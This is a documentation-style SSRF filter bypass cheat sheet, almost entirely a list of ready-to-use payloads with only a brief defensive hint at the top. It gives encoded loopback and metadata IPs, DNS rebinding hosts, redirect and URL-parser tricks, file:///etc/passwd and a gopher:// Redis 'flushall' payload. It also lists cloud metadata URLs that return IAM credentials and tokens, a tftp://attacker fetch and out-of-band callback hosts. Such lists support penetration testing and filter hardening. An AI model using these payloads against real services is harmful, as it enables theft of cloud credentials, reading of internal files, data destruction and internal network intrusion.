---
title: "SSRF Filter Bypass Cheat Sheet: IP Encoding and URL Parsing"
description: >-
  SSRF filter bypass probes for IP encodings, DNS behavior, redirects, URL parser differences, alternate schemes and cloud metadata access.
icon: filter
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SSRF Filter Bypass

## SSRF Filter Bypass — Cheat Sheet

{% hint style="info" %}
**What is SSRF Filter Bypass?**

SSRF filters can fail when a URL passes one interpretation but the server later fetches a different destination. Validation needs to cover normalized schemes, resolved addresses, redirects, and the address actually used for the connection.
{% endhint %}

<details open>

<summary>IP Address Encodings</summary>

{% code title="Decimal" overflow="wrap" %}
```text
http://2130706433/
```
{% endcode %}

{% code title="Hex" overflow="wrap" %}
```text
http://0x7f000001/
```
{% endcode %}

{% code title="Octal" overflow="wrap" %}
```text
http://0177.0.0.1/
```
{% endcode %}

{% code title="Mixed/short" overflow="wrap" %}
```text
http://0x7f.1/
```
{% endcode %}

{% code title="Shorthand" overflow="wrap" %}
```text
http://127.1/
```
{% endcode %}

{% code title="0.0.0.0" overflow="wrap" %}
```text
http://0/
```
{% endcode %}

{% code title="IPv6" overflow="wrap" %}
```text
http://[::1]/  http://[::ffff:127.0.0.1]/  http://[0:0:0:0:0:ffff:7f00:1]/
```
{% endcode %}

{% code title="Metadata IP" overflow="wrap" %}
```text
http://2852039166/  →  169.254.169.254 = http://0xa9fea9fe/
```
{% endcode %}

</details>

<details open>

<summary>DNS-Based Bypasses</summary>

{% code title="Wildcard DNS" overflow="wrap" %}
```text
http://127.0.0.1.nip.io/  http://169.254.169.254.nip.io/
```
{% endcode %}

{% code title="Resolves-to-loopback" overflow="wrap" %}
```text
http://localtest.me/  http://customer1.app.localhost.my.company.127.0.0.1.nip.io/
```
{% endcode %}

{% code title="DNS rebinding" overflow="wrap" %}
```text
TTL=0 record flipping (allowed.com → 169.254.169.254)
```
{% endcode %}

{% code title="rbndr.us" overflow="wrap" %}
```text
rebinder: 7f000001.a9fea9fe.rbndr.us
```
{% endcode %}

{% code title="Tooling" overflow="wrap" %}
```text
Singularity of Origin / taviso rbndr payload host
```
{% endcode %}

{% code title="Split-horizon" overflow="wrap" %}
```text
internal CNAME / split-horizon name (intranet.corp.example.com)
```
{% endcode %}

</details>

<details open>

<summary>Redirect &amp; Open-Redirect Chaining</summary>

{% code title="302 chain" overflow="wrap" %}
```text
https://allowed-host.com/redirect?url=http://169.254.169.254/latest/meta-data/
```
{% endcode %}

{% code title="Attacker-controlled redirect" overflow="wrap" %}
```http
HTTP/1.1 302 Found\nLocation: http://127.0.0.1:6379/
```
{% endcode %}

{% code title="Scheme switch via redirect" overflow="wrap" %}
```text
Location: gopher://127.0.0.1:6379/_<redis payload>
```
{% endcode %}

{% code title="Redirect + encoding" overflow="wrap" %}
```text
redirect to http://[::ffff:a9fe:a9fe]/latest/meta-data/
```
{% endcode %}

{% code title="Multi-hop" overflow="wrap" %}
```text
30x loop: a.com → b.com → 169.254.169.254
```
{% endcode %}

{% code title="Non-3xx redirect" overflow="wrap" %}
```text
Refresh: 0; url=http://169.254.169.254/  (meta-refresh / Refresh header)
```
{% endcode %}

</details>

<details open>

<summary>URL Parser Confusion</summary>

{% code title="Userinfo" overflow="wrap" %}
```text
http://expected-host.com@169.254.169.254/
```
{% endcode %}

{% code title="Fragment" overflow="wrap" %}
```text
http://169.254.169.254#@expected-host.com/
```
{% endcode %}

{% code title="Query" overflow="wrap" %}
```text
http://169.254.169.254?x=expected-host.com
```
{% endcode %}

{% code title="Backslash" overflow="wrap" %}
```text
http://expected-host.com\@169.254.169.254/
```
{% endcode %}

{% code title="Encoding/null" overflow="wrap" %}
```text
http://169.254.169.254%2f%2f@expected-host.com/  /  http://169.254.169.254%00.expected-host.com/
```
{% endcode %}

{% code title="Double-@" overflow="wrap" %}
```text
http://expected-host.com:80\@\@169.254.169.254/
```
{% endcode %}

{% code title="Unicode" overflow="wrap" %}
```text
http://169。254。169。254/  /  http://①⑥⑨.②⑤④.①⑥⑨.②⑤④
```
{% endcode %}

{% code title="Differential" overflow="wrap" %}
```text
ParserA (validator) vs ParserB (HTTP client)
```
{% endcode %}

</details>

<details open>

<summary>Alternate Schemes &amp; Protocol Smuggling</summary>

{% code title="file://" overflow="wrap" %}
```text
file:///etc/passwd  /  file:///proc/self/environ
```
{% endcode %}

{% code title="gopher://" overflow="wrap" %}
```text
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A...
```
{% endcode %}

{% code title="dict://" overflow="wrap" %}
```text
dict://127.0.0.1:6379/INFO  /  dict://127.0.0.1:11211/stat
```
{% endcode %}

{% code title="Scheme obfuscation" overflow="wrap" %}
```text
http://169.254.169.254\t/latest/  /  ht\ntp://...  /  HtTp://
```
{% endcode %}

{% code title="Other schemes" overflow="wrap" %}
```text
ldap://127.0.0.1:389/  /  tftp://attacker/x  /  sftp://internal
```
{% endcode %}

{% code title="JVM / unix-socket" overflow="wrap" %}
```text
jar:http://169.254.169.254!/  /  netdoc:/etc/passwd  /  http+unix:///var/run/docker.sock
```
{% endcode %}

</details>

<details open>

<summary>Cloud Metadata Reach</summary>

{% code title="AWS IMDSv1" overflow="wrap" %}
```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
```
{% endcode %}

{% code title="AWS IMDSv2" overflow="wrap" %}
```text
PUT /latest/api/token  X-aws-ec2-metadata-token-ttl-seconds: 21600  →  then GET with X-aws-ec2-metadata-token
```
{% endcode %}

{% code title="GCP" overflow="wrap" %}
```text
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token  (Metadata-Flavor: Google)
```
{% endcode %}

{% code title="Azure" overflow="wrap" %}
```text
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/  (Metadata: true)
```
{% endcode %}

{% code title="Other clouds" overflow="wrap" %}
```text
http://100.100.100.200/latest/meta-data/  (Alibaba)  /  http://169.254.169.254/openstack/latest/meta_data.json
```
{% endcode %}

{% code title="User-data" overflow="wrap" %}
```text
http://169.254.169.254/latest/user-data  /  GCP .../instance/attributes/startup-script
```
{% endcode %}

{% code title="Chained reach" overflow="wrap" %}
```text
Reach via redirect: https://allowed.com/r?u=http://169.254.169.254/...  +  DNS rebind 169-254-169-254.rebind
```
{% endcode %}

</details>

<details open>

<summary>Blind SSRF &amp; Detection</summary>

{% code title="OOB confirm" overflow="wrap" %}
```text
http://<id>.oast.fun  /  http://<sub>.burpcollaborator.net
```
{% endcode %}

{% code title="DNS-only egress" overflow="wrap" %}
```text
DNS-only canary: http://<id>.dns.oast.live
```
{% endcode %}

{% code title="Port scan" overflow="wrap" %}
```text
timing oracle: http://127.0.0.1:22 (open) vs http://127.0.0.1:81 (closed)
```
{% endcode %}

{% code title="Error oracle" overflow="wrap" %}
```text
differential errors: 'connection refused' vs TLS error vs timeout
```
{% endcode %}

{% code title="Where to look" overflow="wrap" %}
```text
headless PDF/screenshot, webhook, avatar-import, og:image, XXE→SSRF sinks
```
{% endcode %}

</details>
